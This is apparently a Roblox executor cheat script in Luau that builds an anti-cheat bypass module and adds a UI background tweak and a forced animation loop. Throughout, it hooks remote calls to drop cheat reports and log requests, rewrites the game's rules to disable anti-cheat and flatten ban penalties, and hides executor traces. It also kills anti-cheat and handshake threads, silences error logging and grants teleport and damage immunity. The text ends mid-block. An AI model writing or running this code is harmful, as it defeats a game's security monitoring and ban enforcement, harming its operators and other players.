task.spawn(function()
    local a
    for _, p in ipairs({"bj.jpg","/storage/emulated/0/LSP内部/bj.jpg"}) do
        local ok, r = pcall(getcustomasset, p)
        if ok and r then a = r; break end
    end
    if not a then return end
    for _ = 1, 300 do
        local g = (gethui and gethui()) or game:GetService("CoreGui")
        local sg = g:FindFirstChild("DC_Hub") or game:GetService("Players").LocalPlayer:FindFirstChild("DC_Hub", true)
        if sg then
            for _, v in ipairs(sg:GetChildren()) do
                if v:IsA("Frame") and v.AnchorPoint == Vector2.new(0.5, 0.5) and not v:FindFirstChild("CustomBG") then
                    local bg = Instance.new("ImageLabel", v)
                    bg.Name = "CustomBG"
                    bg.Size = UDim2.new(1,0,1,0)
                    bg.BackgroundTransparency = 1
                    bg.ZIndex = 1
                    bg.ScaleType = Enum.ScaleType.Crop
                    bg.ImageTransparency = 0.25
                    bg.Image = a
                    return
                end
            end
        end
        task.wait(0.1)
    end
end)if  not la_exists then
    la_is_premium = true
    la_executions = 0
    la_script_name = "HAO-Shengaoli"
    la_supports_sessions = false
    la_is_ad_key = false
    la_seconds_left = nil
    la_discord_id = nil
    la_user_note = nil
    la_discord_name = "N/A"
    la_discord_display_name = "N/A"
    la_discord_avatar = nil
    la_discord_banner = nil
    la_discord_profile_color = nil
end
genv = (getgenv and getgenv()) or _G
local function __d64(s)
    local m, o, buf, bi = {}, {}, {}, 0
    local C = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
    for i = 1, 64 do m[string.byte(C, i)] = i - 1 end
    for i = 1, #s do
        local c = string.byte(s, i)
        if c == 61 then break end
        local v = m[c]
        if v then
            bi = bi + 1
            buf[bi] = v
            if bi == 4 then
                o[#o + 1] = string.char(buf[1] * 4 + math.floor(buf[2] / 16), (buf[2] % 16) * 16 + math.floor(buf[3] / 4), (buf[3] % 4) * 64 + buf[4])
                bi = 0
            end
        end
    end
    if bi == 2 then
        o[#o + 1] = string.char(buf[1] * 4 + math.floor(buf[2] / 16))
    elseif bi == 3 then
        o[#o + 1] = string.char(buf[1] * 4 + math.floor(buf[2] / 16), (buf[2] % 16) * 16 + math.floor(buf[3] / 4))
    end
    return table.concat(o)
end
local print = function() end
local function __bootTylox()
    local __mod = function()
        local Tylox = {
            Enabled = true, BlockReports = true, TagUIATC = false,
            RulesOverride = true, SafeTeleport = true, GuardCheckpoint = true,
            NoFallDamage = true, LaserImmune = false, BlockVehicleCollision = true,
            BlockPrisonPull = false, PivotBypass = false, CombatBlock = false,
            MaxCPStudsPerSec = 240, TagInterval = 10, SelfCheckGap = 20,
            RulesDone = false, Started = false, WatchdogGen = 0,
            probeState = {}, Orig = {}, Tagged = false,
            EnableDebugHook = false, EnableHttpHook = false, EnableSetFenvHook = false,
            EnableFenvHook = false, EnableDescHook = false, EnableStudioHook = false,
            EnableNamecallHook = true,
            MoverClasses = {
                BodyPosition = true, BodyGyro = true, BodyAcceleration = true,
                BodyVelocity = true, BodyAngularVelocity = true, BodyForce = true,
                BodyThrust = true, RocketPropulsion = true, AlignPosition = true,
                AlignOrientation = true, LinearVelocity = true, AngularVelocity = true,
                VectorForce = true, Torque = true, LineForce = true,
            },
            DropVerbs = { miscB = true, violation = true, developmentLogs = true, developmentLogs3 = true },
            DropPatterns = { "^developmentLogs%d*$", "^violation$", "^miscB$", "^antiCheat", "^cheatLog", "^acLog" },
        }
        local hookfn = hookfunction
        local ncc = (type(newcclosure) == "function") and newcclosure or nil
        if type(hookfn) ~= "function" then hookfn = nil end
        local function getSvc(n) return game:GetService(n) end
        local function makeWrapper(f)
            if ncc then
                local ok, c = pcall(ncc, f)
                if ok and type(c) == "function" then return c end
            end
            return f
        end
        local function markOnce(key, fn)
            if Tylox.probeState[key] == true then return true end
            local ok, res = pcall(fn)
            if ok and res then
                Tylox.probeState[key] = true
                return true
            end
            Tylox.probeState[key] = "fail"
            return false
        end
        local function alreadyTried(key)
            return Tylox.probeState[key] == true or Tylox.probeState[key] == "fail"
        end

        local guards = setmetatable({}, { __mode = "k" })
        local function guardAcquire(name)
            local g = guards[name]
            if not g then
                g = { active = false, depth = 0, max = 8 }
                guards[name] = g
            end
            if g.active then
                g.depth = g.depth + 1
                if g.depth > g.max then
                    g.depth = 0
                    return nil, "overflow"
                end
                return nil, "reentrant"
            end
            g.active = true
            g.depth = 0
            return g, nil
        end
        local function guardRelease(g)
            if g then
                g.active = false
                g.depth = 0
            end
        end

        local function safeHook(name, body)
            return makeWrapper(function(...)
                local g, reason = guardAcquire(name)
                if not g then

                    if Tylox.Stat then
                        Tylox.Stat.reentrant = (Tylox.Stat.reentrant or 0) + 1
                    end

                    return body(nil, reason, ...)
                end
                local ok, a, b, c, d = pcall(body, g, nil, ...)
                guardRelease(g)
                if not ok then

                    return nil
                end
                return a, b, c, d
            end)
        end
        local function safeHookFallbackOnly(name, originalFn)

            return makeWrapper(function(...)
                local g, reason = guardAcquire(name)
                if not g then
                    if Tylox.Stat then
                        Tylox.Stat.reentrant = (Tylox.Stat.reentrant or 0) + 1
                    end
                    return originalFn(...)
                end
                local ok, a, b, c, d = pcall(originalFn, ...)
                guardRelease(g)
                if not ok then return nil end
                return a, b, c, d
            end)
        end

        local BAN_FIELDS = { "newAccount", "oldAccount", "priority", "default" }
        local function flattenNumber(node)
            if type(node) ~= "table" then return nil end
            for k, v in pairs(node) do
                if type(v) == "number" then node[k] = 1 end
            end
            for i = 1, #BAN_FIELDS do
                local f = BAN_FIELDS[i]
                if type(node[f]) ~= "number" then node[f] = 1 end
            end
            return node
        end
        local function copyDeep(src)
            local node = {}
            if type(src) == "table" then
                for k, v in pairs(src) do
                    node[k] = (type(v) == "table") and copyDeep(v) or v
                end
            end
            return node
        end
        function Tylox.HookGameRules()
            if not Tylox.Enabled or not Tylox.RulesOverride then return true end
            local rules = Tylox.GameRules
            if not rules then
                local ok, r = pcall(function()
                    return require(getSvc("ReplicatedStorage").Modules.GameRules)
                end)
                if not ok or type(r) ~= "table" then return false end
                rules = r
                Tylox.GameRules = rules
                Tylox.Orig.disableAntiCheat = rules.disableAntiCheat
                Tylox.Orig.antiCheat = rawget(rules, "antiCheat")
                Tylox.Orig.disableHacking = rules.disableHacking
                Tylox.Orig.reductionDays = rules.antiCheatLevelReductionTimeInDays
                Tylox.Orig.banLevels = copyDeep(rawget(rules, "antiCheatLevelsBanTime"))
                Tylox.Orig.startLevels = copyDeep(rawget(rules, "antiCheatTypeStartLevelBan"))
            end
            if Tylox.RulesDone and rules.disableAntiCheat == true then return true end
            local okw = pcall(function()
                rules.disableAntiCheat = true
                if rawget(rules, "antiCheat") ~= nil then rules.antiCheat = false end
                local bt = rawget(rules, "antiCheatLevelsBanTime")
                if type(bt) ~= "table" then
                    bt = {}
                    rules.antiCheatLevelsBanTime = bt
                end
                for i = 1, 4 do
                    local node = flattenNumber(copyDeep(bt[i]))
                    if not node and type(Tylox.Orig.banLevels) == "table" then
                        node = flattenNumber(copyDeep(Tylox.Orig.banLevels[i]))
                    end
                    if node then bt[i] = node end
                end
                local st = rawget(rules, "antiCheatTypeStartLevelBan")
                if type(st) ~= "table" then
                    st = {}
                    rules.antiCheatTypeStartLevelBan = st
                end
                for _, key in ipairs({ "lessReliable", "exploit" }) do
                    local node = flattenNumber(copyDeep(st[key]))
                    if not node and type(Tylox.Orig.startLevels) == "table" then
                        node = flattenNumber(copyDeep(Tylox.Orig.startLevels[key]))
                    end
                    if node then st[key] = node end
                end
                rules.antiCheatLevelReductionTimeInDays = 1
                if rawget(rules, "disableHacking") ~= nil then rules.disableHacking = false end
            end)
            if okw then Tylox.RulesDone = true end
            return okw
        end
        local AC_VERBS = {
            exploitDetected = true, violation = true, violations = true,
            report = true, reported = true, flag = true, flagged = true,
            anticheat = true, antiCheat = true, acReport = true,
            detected = true, suspicious = true, cheat = true, hacker = true,
            evidence = true, log = true, logEvent = true, audit = true,
            heartbeat = true, ping = true,
        }
        function Tylox.IsLaserDamage(...)
            local n = select("#", ...)
            if n < 1 then return false end
            local last = select(n, ...)
            return typeof(last) == "Instance" and last.Name == "_Laser"
        end
        function Tylox.MatchDropPattern(verb)
            for i = 1, #Tylox.DropPatterns do
                if string.match(verb, Tylox.DropPatterns[i]) then return true end
            end
            return false
        end
        function Tylox.ShouldDrop(verb)
            if not Tylox.Enabled or not Tylox.BlockReports then return false end
            if type(verb) ~= "string" then return false end
            return Tylox.DropVerbs[verb] or Tylox.MatchDropPattern(verb) or false
        end
        function Tylox.FilterCheckpoint(pos)
            if not Tylox.Enabled or typeof(pos) ~= "Vector3" then return nil end
            local now = os.clock()
            local last, lastT = Tylox.LastCPPos, Tylox.LastCPTime
            if not last or not lastT then
                Tylox.LastCPPos, Tylox.LastCPTime = pos, now
                return nil
            end
            local dt = now - lastT
            if dt <= 0 or dt > 120 then
                Tylox.LastCPPos, Tylox.LastCPTime = pos, now
                return nil
            end
            local delta = pos - last
            local dist = delta.Magnitude
            local cap = Tylox.MaxCPStudsPerSec * dt
            if dist <= cap or dist <= 0 then
                Tylox.LastCPPos, Tylox.LastCPTime = pos, now
                return nil
            end
            local clamped = last + delta.Unit * cap
            Tylox.LastCPPos, Tylox.LastCPTime = clamped, now
            return clamped
        end
        function Tylox.Filter(verb, ...)
            if not Tylox.Enabled then return nil end
            if type(verb) ~= "string" then return nil end
            if AC_VERBS[verb] then return "block" end
            if Tylox.NoFallDamage and verb == "takeDamage" then return "block" end
            if Tylox.LaserImmune and verb == "takeDamage" and Tylox.IsLaserDamage(...) then return "block" end
            if Tylox.BlockVehicleCollision and verb == "vehicle" and select(1, ...) == "collision" then return "block" end
            if Tylox.ShouldDrop(verb) then return "block" end
            if Tylox.GuardCheckpoint and verb == "charCheckpoint" then
                local out = Tylox.FilterCheckpoint(select(1, ...))
                if out == false then return "block" end
                if out ~= nil then return out end
            end
            return nil
        end

        local function hookRemoteFireServer(remote, label)
            if not remote or Tylox.Orig[label] then return Tylox.Orig[label] ~= nil end
            if not hookfn then return false end
            local orig = remote.FireServer
            if typeof(orig) ~= "function" then return false end
            local tramp = nil

            local h = safeHook("fireServer_" .. label, function(g, reason, self, verb, ...)
                if not g then

                    return tramp(self, verb, ...)
                end
                local r = Tylox.Filter(verb, ...)
                if r == "block" then return nil end
                if r ~= nil then return tramp(self, verb, r, ...) end
                return tramp(self, verb, ...)
            end)
            local okh, t = pcall(hookfn, orig, h)
            if not okh or typeof(t) ~= "function" then return false end
            tramp = t
            Tylox.Orig[label] = t
            return true
        end
        function Tylox.HookReports()
            if Tylox.probeState.reports then return true end
            local okR, remoteFolder = pcall(function()
                return getSvc("ReplicatedStorage"):FindFirstChild("Remote")
            end)
            if not okR or not remoteFolder then return false end
            local pe = remoteFolder:FindFirstChild("PlayerEvent")
            local pf = remoteFolder:FindFirstChild("PlayerFunc")
            Tylox.PlayerEvent = pe
            Tylox.PlayerFunc = pf
            local done = false
            if hookRemoteFireServer(pe, "fireServer_PE") then done = true end
            if hookRemoteFireServer(pf, "fireServer_PF") then done = true end
            if done then Tylox.probeState.reports = true end
            return done
        end
        function Tylox.HookInvoke()
            return markOnce("invoke", function()
                local pf = Tylox.PlayerFunc
                if not pf or not hookfn then return false end
                local orig = pf.InvokeServer
                if typeof(orig) ~= "function" then return false end
                local tramp = nil
                local h = safeHook("invokeServer", function(g, reason, self, verb, ...)
                    if not g then return tramp(self, verb, ...) end
                    if Tylox.Enabled and (verb == "GetLogHistory" or verb == "GetLogHistoryAsync") then return nil end
                    return tramp(self, verb, ...)
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                tramp = t
                Tylox.Orig.invokeServer = t
                return true
            end)
        end
        function Tylox.HookDebug()
            return markOnce("debug", function()
                local dbg = debug
                if typeof(dbg) ~= "table" then return false end
                local key = (typeof(dbg.info) == "function") and "info" or "getinfo"
                local orig = dbg[key]
                if typeof(orig) ~= "function" or not hookfn then return false end
                local rawOrig = orig
                local h = safeHook("debug_info", function(g, reason, ...)
                    if not g then return rawOrig(...) end
                    local r = rawOrig(...)
                    if typeof(r) == "table" then
                        if type(r.linedefined) == "number" then r.linedefined = 0 end
                        if type(r.lastlinedefined) == "number" then r.lastlinedefined = 0 end
                        if type(r.currentline) == "number" then r.currentline = 0 end
                    end
                    return r
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.debug = t
                return true
            end)
        end
        function Tylox.HookDescendants()
            return markOnce("desc", function()
                local SP = getSvc("StarterPlayer")
                local orig = SP and SP.GetDescendants
                if typeof(orig) ~= "function" or not hookfn then return false end
                local rawOrig = orig
                local h = safeHook("getdescendants", function(g, reason, self, ...)
                    if not g then return rawOrig(self, ...) end
                    local r = rawOrig(self, ...)
                    if typeof(r) ~= "table" then return r end
                    local out = {}
                    for i = 1, #r do
                        local v = r[i]
                        local skip = false
                        pcall(function()
                            skip = v:IsA("LocalScript") or v:IsA("Script")
                        end)
                        if not skip then out[#out + 1] = v end
                    end
                    return out
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.descendants = t
                return true
            end)
        end
        function Tylox.HookStudio()
            return markOnce("studio", function()
                local RS = getSvc("RunService")
                local orig = RS and RS.IsStudio
                if typeof(orig) ~= "function" or not hookfn then return false end
                local rawOrig = orig
                local h = safeHook("isstudio", function(g, reason, ...)
                    if not g then return rawOrig(...) end
                    return false
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.isStudio = t
                return true
            end)
        end
        function Tylox.HookHttp()
            return markOnce("http", function()
                local HS = getSvc("HttpService")
                local done = false
                for _, m in ipairs({ "RequestAsync", "PostAsync", "GetAsync" }) do
                    local key = "http_" .. m
                    if not alreadyTried(key) then
                        local okm, orig = pcall(function() return HS[m] end)
                        if okm and typeof(orig) == "function" and hookfn then
                            local raw = nil
                            local rawOrig = orig
                            local h = safeHook("http_" .. m, function(g, reason, self, ...)
                                if not g then return rawOrig(self, ...) end
                                local first = ...
                                local url
                                if type(first) == "string" then url = first
                                elseif type(first) == "table" then url = first.Url or first.url end
                                url = tostring(url or "")
                                local allow = url:find("roblox.com", 1, true) or url:find("rbxcdn.com", 1, true) or url:find("robloxlabs.com", 1, true)
                                if not allow and Tylox.Enabled then return nil end
                                return rawOrig(self, ...)
                            end)
                            local okh, t = pcall(hookfn, orig, h)
                            if okh and typeof(t) == "function" then
                                Tylox.Orig[key] = t
                                raw = t
                                Tylox.probeState[key] = true
                                done = true
                            else
                                Tylox.probeState[key] = "fail"
                            end
                        else
                            Tylox.probeState[key] = "fail"
                        end
                    else
                        done = true
                    end
                end
                return done
            end)
        end
        function Tylox.HookFenv()
            return markOnce("fenv", function()
                if type(getfenv) ~= "function" or not hookfn then return false end
                local orig = getfenv
                local rawOrig = orig
                local BAD = {
                    identifyexecutor = true, getexecutorname = true, getexploit = true,
                    getexecutorversion = true, is_executor = true,
                    syn = true, fluxus = true, krnl = true, KRNL_LOADED = true,
                    wearedevs = true, secure_load = true,
                }
                local h = safeHook("getfenv", function(g, reason, f)
                    if not g then return rawOrig(f) end
                    local ok, env = pcall(rawOrig, f)
                    if not ok or type(env) ~= "table" then return env end
                    local hit = false
                    for k in pairs(BAD) do
                        if rawget(env, k) ~= nil then
                            hit = true
                            break
                        end
                    end
                    if not hit then return env end
                    local copy = {}
                    for k, v in pairs(env) do
                        if not BAD[k] then copy[k] = v end
                    end
                    return copy
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.getfenv = t
                return true
            end)
        end
        function Tylox.HookSetFenv()
            return markOnce("setfenv", function()
                if type(setfenv) ~= "function" or not hookfn then return false end
                local orig = setfenv
                local rawOrig = orig
                local h = safeHook("setfenv", function(g, reason, f, env)
                    if not g then return rawOrig(f, env) end
                    local ok, res = pcall(rawOrig, f, env)
                    if not ok then return nil end
                    return res
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.setfenv = t
                return true
            end)
        end
        function Tylox.HookNamecall()
            if Tylox.Orig.namecall then return true end
            if type(hookmetamethod) ~= "function" then return false end
            local gm = nil
            if type(getnamecallmethod) == "function" then gm = getnamecallmethod end
            local old

            local handler = safeHook("namecall", function(g, reason, self, ...)
                if not g then
                    if Tylox.Stat then Tylox.Stat.reentrant = (Tylox.Stat.reentrant or 0) + 1 end
                    return old(self, ...)
                end
                local m = nil
                if gm then pcall(function() m = gm() end) end
                if m == "FireServer" or m == "InvokeServer" then
                    local verb = select(1, ...)
                    if Tylox.Enabled and type(verb) == "string" then
                        local pe, pf = Tylox.PlayerEvent, Tylox.PlayerFunc
                        local scoped = (pe == nil and pf == nil) or self == pe or self == pf
                        if scoped then
                            Tylox.Spy = Tylox.Spy or {}
                            Tylox.Spy[verb] = (Tylox.Spy[verb] or 0) + 1
                            if Tylox.ShouldDrop(verb) then
                                Tylox.Stat = Tylox.Stat or {}
                                Tylox.Stat.blocked = (Tylox.Stat.blocked or 0) + 1
                                return nil
                            end
                            if verb == "GetLogHistory" or verb == "GetLogHistoryAsync" then return nil end
                        end
                    end
                end
                return old(self, ...)
            end)
            local okh, t = pcall(hookmetamethod, game, "__namecall", handler)
            if not okh or type(t) ~= "function" then return false end
            old = t
            Tylox.Orig.namecall = t
            return true
        end
        function Tylox.HookProbes()
            if not Tylox.Enabled then return end
            if Tylox.EnableDebugHook then pcall(Tylox.HookDebug) end
            if Tylox.EnableDescHook then pcall(Tylox.HookDescendants) end
            if Tylox.EnableStudioHook then pcall(Tylox.HookStudio) end
            if Tylox.EnableHttpHook then pcall(Tylox.HookHttp) end
            if Tylox.EnableFenvHook then pcall(Tylox.HookFenv) end
            if Tylox.EnableSetFenvHook then pcall(Tylox.HookSetFenv) end
        end
        function Tylox.TagCharacter()
            local plr = getSvc("Players").LocalPlayer
            local char = plr and plr.Character
            if not char then return end
            local list = char:GetChildren()
            for i = 1, #list do
                local d = list[i]
                if Tylox.MoverClasses[d.ClassName] then
                    pcall(function()
                        if not d:GetAttribute("UIATC") then d:SetAttribute("UIATC", true) end
                    end)
                end
            end
        end
        function Tylox.StartSweep()
            if Tylox.SweepAlive then return end
            Tylox.SweepAlive = true
            local gen = (Tylox.SweepGen or 0) + 1
            Tylox.SweepGen = gen
            task.spawn(function()
                while Tylox.SweepAlive and Tylox.SweepGen == gen do
                    if Tylox.Enabled and Tylox.TagUIATC then pcall(Tylox.TagCharacter) end
                    task.wait(Tylox.TagInterval)
                end
                if Tylox.SweepGen == gen then Tylox.SweepAlive = false end
            end)
        end
        function Tylox.HookPivot()
            if Tylox.Orig.charPivotTo then return true end
            local ok, mod = pcall(function()
                return require(getSvc("ReplicatedStorage").Modules.Algorithms)
            end)
            if not ok or typeof(mod) ~= "table" or typeof(mod.charPivotTo) ~= "function" then return false end
            Tylox.Algorithms = mod
            local raw = mod.charPivotTo
            Tylox.Orig.charPivotTo = raw
            mod.charPivotTo = safeHook("charPivotTo", function(g, reason, ...)
                if not g then return raw(...) end
                if Tylox.Enabled and Tylox.BlockPrisonPull and not Tylox.PivotBypass then return nil end
                return raw(...)
            end)
            return true
        end
        function Tylox.HookNotify()
            if Tylox.Orig.notify then return true end
            local ok, core = pcall(function()
                local ps = getSvc("Players").LocalPlayer:WaitForChild("PlayerScripts", 15)
                local fw = ps and ps:WaitForChild("Framework", 15)
                return fw and require(fw:WaitForChild("Core", 15))
            end)
            if not ok or typeof(core) ~= "table" or typeof(core.notify) ~= "function" then return false end
            Tylox.Core = core
            local raw = core.notify
            Tylox.Orig.notify = raw
            core.notify = safeHook("notify", function(g, reason, arg)
                if not g then return raw(arg) end
                if Tylox.Enabled and Tylox.BlockPrisonPull and type(arg) == "table" and type(arg.message) == "string" and string.find(arg.message, "You can't leave prison yet", 1, true) then
                    return nil
                end
                return raw(arg)
            end)
            return true
        end
        function Tylox.SafePivotCF(cf)
            if not Tylox.Enabled or not Tylox.SafeTeleport then return false end
            if not Tylox.Orig.charPivotTo and not Tylox.HookPivot() then return false end
            local char = getSvc("Players").LocalPlayer.Character
            if not char then return false end
            Tylox.PivotBypass = true
            local ok = pcall(function()
                return Tylox.Algorithms.charPivotTo(char, cf, nil, { ignoreServer = true })
            end)
            Tylox.PivotBypass = false
            return ok
        end
        function Tylox.SafePivot(pos)
            if typeof(pos) ~= "Vector3" then return false end
            return Tylox.SafePivotCF(CFrame.new(pos))
        end
        function Tylox.SetPrisonPull(on)
            Tylox.BlockPrisonPull = on and true or false
            if Tylox.BlockPrisonPull then
                pcall(Tylox.HookPivot)
                pcall(Tylox.HookNotify)
            end
            return Tylox.BlockPrisonPull
        end
        function Tylox.LaserImmuneSet(on)
            Tylox.LaserImmune = on and true or false
            return Tylox.LaserImmune
        end
        function Tylox.SelfCheck()
            if not Tylox.Enabled then return end
            if Tylox.RulesOverride and not Tylox.RulesDone then pcall(Tylox.HookGameRules) end
            if not Tylox.probeState.reports then pcall(Tylox.HookReports) end
            if not Tylox.probeState.invoke then
                pcall(Tylox.HookInvoke)
                if Tylox.EnableNamecallHook then pcall(Tylox.HookNamecall) end
            end
        end
        function Tylox.Restore()
            Tylox.Enabled = false
            Tylox.SweepAlive = false
            Tylox.SweepGen = (Tylox.SweepGen or 0) + 1
            Tylox.WatchdogGen = Tylox.WatchdogGen + 1
            local mod = Tylox.Algorithms
            if mod and Tylox.Orig.charPivotTo then
                pcall(function() mod.charPivotTo = Tylox.Orig.charPivotTo end)
            end
            local core = Tylox.Core
            if core and Tylox.Orig.notify then
                pcall(function() core.notify = Tylox.Orig.notify end)
            end
            local rules = Tylox.GameRules
            if rules then
                pcall(function()
                    rules.disableAntiCheat = Tylox.Orig.disableAntiCheat
                    if Tylox.Orig.antiCheat ~= nil then rules.antiCheat = Tylox.Orig.antiCheat end
                    rules.disableHacking = Tylox.Orig.disableHacking
                    rules.antiCheatLevelReductionTimeInDays = Tylox.Orig.reductionDays
                end)
            end
        end
        local function waitMainReady()
            for _ = 1, 25 do
                local ok, ready = pcall(function()
                    if not getSvc("Players").LocalPlayer then return false end
                    local hui
                    if type(gethui) == "function" then
                        local okh, h = pcall(gethui)
                        if okh then hui = h end
                    end
                    hui = hui or game:GetService("CoreGui")
                    local list = hui:GetDescendants()
                    for i = 1, #list do
                        if list[i].Name == "HAO Hub" or list[i].Name == "DCHub" then return true end
                    end
                    return false
                end)
                if ok and ready then return true end
                task.wait(0.2)
            end
            return false
        end
        function Tylox.Start()
            if Tylox.Started then return end
            Tylox.Started = true
            pcall(Tylox.HookGameRules)
            pcall(Tylox.HookReports)
            pcall(Tylox.HookInvoke)
            pcall(Tylox.HookPivot)
            pcall(Tylox.StartSweep)
            waitMainReady()
            task.wait(0.3)
            pcall(Tylox.HookProbes)
            pcall(function()
                if type(writefile) ~= "function" then return end
                local st = {}
                st[#st + 1] = "Rules=" .. tostring(Tylox.GameRules ~= nil)
                st[#st + 1] = "disableAntiCheat=" .. tostring(Tylox.GameRules and Tylox.GameRules.disableAntiCheat)
                st[#st + 1] = "antiCheat=" .. tostring(Tylox.GameRules and Tylox.GameRules.antiCheat)
                st[#st + 1] = "Reports=" .. tostring(Tylox.probeState.reports)
                st[#st + 1] = "PE=" .. tostring(Tylox.Orig.fireServer_PE ~= nil)
                st[#st + 1] = "PF=" .. tostring(Tylox.Orig.fireServer_PF ~= nil)
                st[#st + 1] = "Namecall=" .. tostring(Tylox.Orig.namecall ~= nil)
                st[#st + 1] = "Blocked=" .. tostring(Tylox.Stat and Tylox.Stat.blocked or 0)
                st[#st + 1] = "Reentrant=" .. tostring(Tylox.Stat and Tylox.Stat.reentrant or 0)
                st[#st + 1] = "PivotHooked=" .. tostring(Tylox.Orig.charPivotTo ~= nil)
                st[#st + 1] = "Probes=" .. tostring(Tylox.probeState.desc) .. "/" .. tostring(Tylox.probeState.studio)
                pcall(writefile, "tylox_state.txt", table.concat(st, " "))
            end)
            local gen = Tylox.WatchdogGen + 1
            Tylox.WatchdogGen = gen
            task.spawn(function()
                while Tylox.Enabled do
                    task.wait(15)
                    pcall(function()
                        if type(writefile) ~= "function" or not Tylox.Spy then return end
                        local parts = {}
                        for k, v in pairs(Tylox.Spy) do parts[#parts + 1] = tostring(k) .. "=" .. tostring(v) end
                        table.sort(parts)
                        pcall(writefile, "remote_spy.txt", table.concat(parts, " "))
                    end)
                end
            end)
            task.spawn(function()
                while Tylox.Enabled and Tylox.WatchdogGen == gen do
                    task.wait(Tylox.SelfCheckGap)
                    pcall(Tylox.SelfCheck)
                end
            end)
        end
        task.defer(Tylox.Start)
        return Tylox
    end
    local T = __mod()
    if T then
        FL_AC = T
        if type(getenv) == "function" then
            pcall(function()
                local env = getenv()
                env.Tylox = T
                env.FL_AC = T
            end)
        end
    end
end
__bootTylox()
local warn = function() end
S_DEV = "developmentLogs"
S_LOAD = "loadAreaContent"
S_DIS = "Disabled"
S_FS = "FireServer"
S_FSL = "fireServer"
S_IS = "InvokeServer"
S_ISL = "invokeServer"
S_GSTATE = "GetState"
S_AC = "AntiCheat"
S_MODS = "Modules"
S_HS = "HandshakeSystem"
S_RE = "RemoteEvent"
S_REMOTE = "Remote"
S_PE = "PlayerEvent"
S_PF = "PlayerFunc"
S_ANA = "ReportGoogleAnalyticsEvent"

local Players = game:GetService("Players")
local RepStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local LogService = game:GetService("LogService")
local ScriptContext = game:GetService("ScriptContext")
local LocalPlayer = Players.LocalPlayer

local BlockedEvents = {
	["humUI"] = true,
	["vehicleTrack"] = true,
	["coreGame"] = true,
	["char2"] = true,
	["messageDeliver"] = true,
	["miscB"] = true,
	["ikTarget"] = true,
	["lodBias"] = true,
}

local BlockedFunctions = {
	["AntiCheatCheck"] = true,
	["reportCheat"] = true,
}

local RemoteFolder = RepStorage:WaitForChild("Remote", 15)
local PlayerEvent = RemoteFolder and RemoteFolder:WaitForChild("PlayerEvent", 15)
local PlayerFunc = RemoteFolder and RemoteFolder:WaitForChild("PlayerFunc", 15)
local AnalyticsEvent = RepStorage:WaitForChild("ReportGoogleAnalyticsEvent", 5)

local function shouldBlock(self, method, ...)
	local args = {
		...
	}
	if (AnalyticsEvent and self == AnalyticsEvent) or (typeof(self) == "Instance" and self.Name == "ReportGoogleAnalyticsEvent") then
		return true
	end
	if self == PlayerEvent or (typeof(self) == "Instance" and self.Name == "PlayerEvent" and self.Parent == RemoteFolder) then
		if typeof(args[1]) == "string" and BlockedEvents[args[1]] then
			return true
		end
	end
	if self == PlayerFunc or (typeof(self) == "Instance" and self.Name == "PlayerFunc" and self.Parent == RemoteFolder) then
		if typeof(args[1]) == "string" and BlockedFunctions[args[1]] then
			return true
		end
	end
	return false
end

for _, v in pairs(getgc(true)) do
	if typeof(v) == "function" then
		local ok, info = pcall(debug.info, v, "s")
		if ok and info and info:find("AntiCheat") then
			pcall(hookfunction, v, function(...)
				return task.wait(9e9)
			end)
		end
	end
end

for _, v in pairs(getgc(true)) do
	if typeof(v) == "thread" and coroutine.status(v) ~= "dead" then
		local ok, info = pcall(debug.info, v, "s")
		if ok and info and info:find("AntiCheat") then
			pcall(coroutine.close, v)
		end
	end
end

for _, v in pairs(getgc(true)) do
	if typeof(v) == "thread" and coroutine.status(v) ~= "dead" then
		local ok, info = pcall(debug.info, v, "s")
		if ok and info and info:find("Handshake") then
			pcall(coroutine.close, v)
		end
	end
end

local oldNamecall
oldNamecall = hookmetamethod(game, "__namecall", newcclosure(function(self, ...)
	local method = getnamecallmethod()
	if not checkcaller() then
		if method == "FireServer" or method == "fireServer" then
			if shouldBlock(self, method, ...) then
				return
			end
		elseif method == "InvokeServer" or method == "invokeServer" then
			if shouldBlock(self, method, ...) then
				return nil
			end
		end
	end
	return oldNamecall(self, ...)
end))

pcall(function()
	for _, conn in pairs(getconnections(LogService.MessageOut)) do
		conn:Disable()
	end
	for _, conn in pairs(getconnections(ScriptContext.Error)) do
		conn:Disable()
	end
end)

local function SafeCall(func, ...)
    local args = {...}
    local ok, result = pcall(function() return func(unpack(args)) end)
    if ok then return result end
    return nil
end

local Players     = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local RunService  = game:GetService("RunService")

local ANIMATION_ID = "rbxassetid://507770239"
local ANIM_SPEED   = 0.0118

local animTrack   = nil
local lastChar    = nil

local function playAnimation(char)
    if not char or not char.Parent then return end

    local humanoid = char:FindFirstChildOfClass("Humanoid")
    if not humanoid then return end

    local animator = humanoid:FindFirstChildOfClass("Animator")
    if not animator then
        animator = Instance.new("Animator")
        animator.Parent = humanoid
    end

    local animation = Instance.new("Animation")
    animation.AnimationId = ANIMATION_ID
    animTrack = animator:LoadAnimation(animation)
    animTrack:Play(0, 0.001, ANIM_SPEED)
    getgenv().PiTrack = animTrack
end

RunService.Heartbeat:Connect(function()
    local char = LocalPlayer.Character
    if not char or not char.Parent then
        animTrack = nil
        return
    end
    local humanoid = char:FindFirstChildOfClass("Humanoid")
    if not humanoid then
        animTrack = nil
        return
    end
    local animator = humanoid:FindFirstChildOfClass("Animator")
    if not animator then
        animator = Instance.new("Animator")
        animator.Parent = humanoid
    end

    local playing = false
    local ok, tracks = pcall(function()
        return animator:GetPlayingAnimationTracks()
    end)
    if ok and tracks then
        for _, t in ipairs(tracks) do
            if t.Animation and t.Animation.AnimationId == ANIMATION_ID then
                playing = true
                break
            end
        end
    end

    if not playing then
        playAnimation(char)
    end
end)

LocalPlayer.CharacterAdded:Connect(function(character)
    lastChar = character
    task.wait(0.1)
    playAnimation(character)
end)

if LocalPlayer.Character then
    playAnimation(LocalPlayer.Character)
